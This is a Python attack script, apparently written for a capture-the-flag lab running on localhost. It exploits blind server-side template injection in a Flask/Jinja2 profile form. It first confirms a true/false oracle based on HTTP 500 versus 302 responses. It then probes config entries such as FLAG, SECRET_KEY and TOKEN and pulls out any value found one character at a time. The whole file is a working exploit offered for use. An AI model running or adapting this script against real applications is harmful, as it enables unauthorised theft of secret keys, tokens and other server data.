import requests
import string
import sys

TARGET = "http://127.0.0.1:32789/profile"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}
BASE_DATA = {
    "lastname": "Doe",
    "email": "john@example.com",
    "loan_amount": "10000.0",
    "loan_term_months": "60",
    "monthly_payment": "212.47"
}

# True branch trigger: accessing __subclasses__() causes 500
TRUE_TRIGGER = "{{''.__class__.__mro__[1].__subclasses__()}}"

def check_condition(payload):
    data = BASE_DATA.copy()
    data["name"] = payload
    try:
        r = requests.post(TARGET, data=data, cookies=COOKIE, allow_redirects=False, timeout=10)
        return r.status_code == 500
    except Exception as e:
        print(f"[!] Request error: {e}")
        return False

# Verify primitive
print("[*] Verifying blind primitive...")
if not check_condition("{% if 1==1 %}" + TRUE_TRIGGER + "{% endif %}"):
    print("[-] True branch did not return 500")
    sys.exit(1)
if check_condition("{% if 1==2 %}{{1}}{% endif %}"):
    print("[-] False branch returned 500")
    sys.exit(1)
print("[+] Primitive OK: 500=True, 302=False")

# Strategy: use lipsum.__globals__.os.path to read flag via attribute access only
# Since os.popen is blocked but os exists, try reading /flag via os module attributes
# Alternative: try config attributes first

print("\n[*] Phase 1: Checking config for flag-like attributes...")
attrs_to_check = ["FLAG", "flag", "SECRET_KEY", "SECRET", "KEY", "TOKEN", "DATA", "CONTENT", "VALUE", "SSTI_FLAG", "APP_FLAG"]
found_path = None

for attr in attrs_to_check:
    # If config.ATTR exists and is truthy -> trigger 500
    payload = "{% if config." + attr + " %}" + TRUE_TRIGGER + "{% endif %}"
    if check_condition(payload):
        print(f"  [+] config.{attr} EXISTS (truthy)")
        found_path = ("config", attr)
        break
    else:
        print(f"  [-] config.{attr} not found or falsy")

if not found_path:
    print("\n[*] Phase 2: Trying request.application.config...")
    for attr in attrs_to_check:
        payload = "{% if request.application.config." + attr + " %}" + TRUE_TRIGGER + "{% endif %}"
        if check_condition(payload):
            print(f"  [+] request.application.config.{attr} EXISTS")
            found_path = ("request.application.config", attr)
            break

if not found_path:
    print("\n[*] Phase 3: Trying self/config via __dict__...")
    # Try accessing self.__dict__ keys
    payload = "{% if self.__dict__ %}" + TRUE_TRIGGER + "{% endif %}"
    if check_condition(payload):
        print("  [+] self.__dict__ accessible")
    else:
        print("  [-] self.__dict__ not accessible")

if not found_path:
    print("\n[-] No flag attribute found in config/request paths")
    print("[*] Trying direct file read via builtins...")
    # Try __builtins__ access
    payload = "{% if __builtins__ %}" + TRUE_TRIGGER + "{% endif %}"
    if check_condition(payload):
        print("  [+] __builtins__ accessible")
    else:
        print("  [-] __builtins__ not accessible")
    
    # Try range-based ord comparison on known objects
    # Since we can't call functions, try string indexing on known values
    # request.endpoint is safe and returns 'profile'
    print("\n[*] Phase 4: Blind extract via request.endpoint as test...")
    test_str = "profile"
    for i in range(len(test_str)):
        c = test_str[i]
        payload = "{% if request.endpoint[" + str(i) + "] == '" + c + "' %}" + TRUE_TRIGGER + "{% endif %}"
        result = check_condition(payload)
        print(f"  [{i}] '{c}' -> {'MATCH' if result else 'NO MATCH'}")
    
    print("\n[!] Manual intervention may be needed. Dumping sandbox boundaries.")
    sys.exit(0)

# Extract value character by character
obj_path, attr_name = found_path
full_path = obj_path + "." + attr_name
print(f"\n[*] Extracting {full_path} value...")
extracted = ""
charset = string.printable.strip().replace("'", "").replace("\\", "")

for pos in range(200):
    found_char = False
    for c in charset:
        # Build payload: {% if full_path[pos] == 'c' %}TRUE_TRIGGER{% endif %}
        payload = "{% if " + full_path + "[" + str(pos) + "] == '" + c + "' %}" + TRUE_TRIGGER + "{% endif %}"
        if check_condition(payload):
            extracted += c
            print(f"  [{pos}] = '{c}' -> {extracted}")
            found_char = True
            break
    if not found_char:
        print(f"  [{pos}] No match, stopping extraction")
        break

print(f"\n[+] EXTRACTED FLAG: {extracted}")
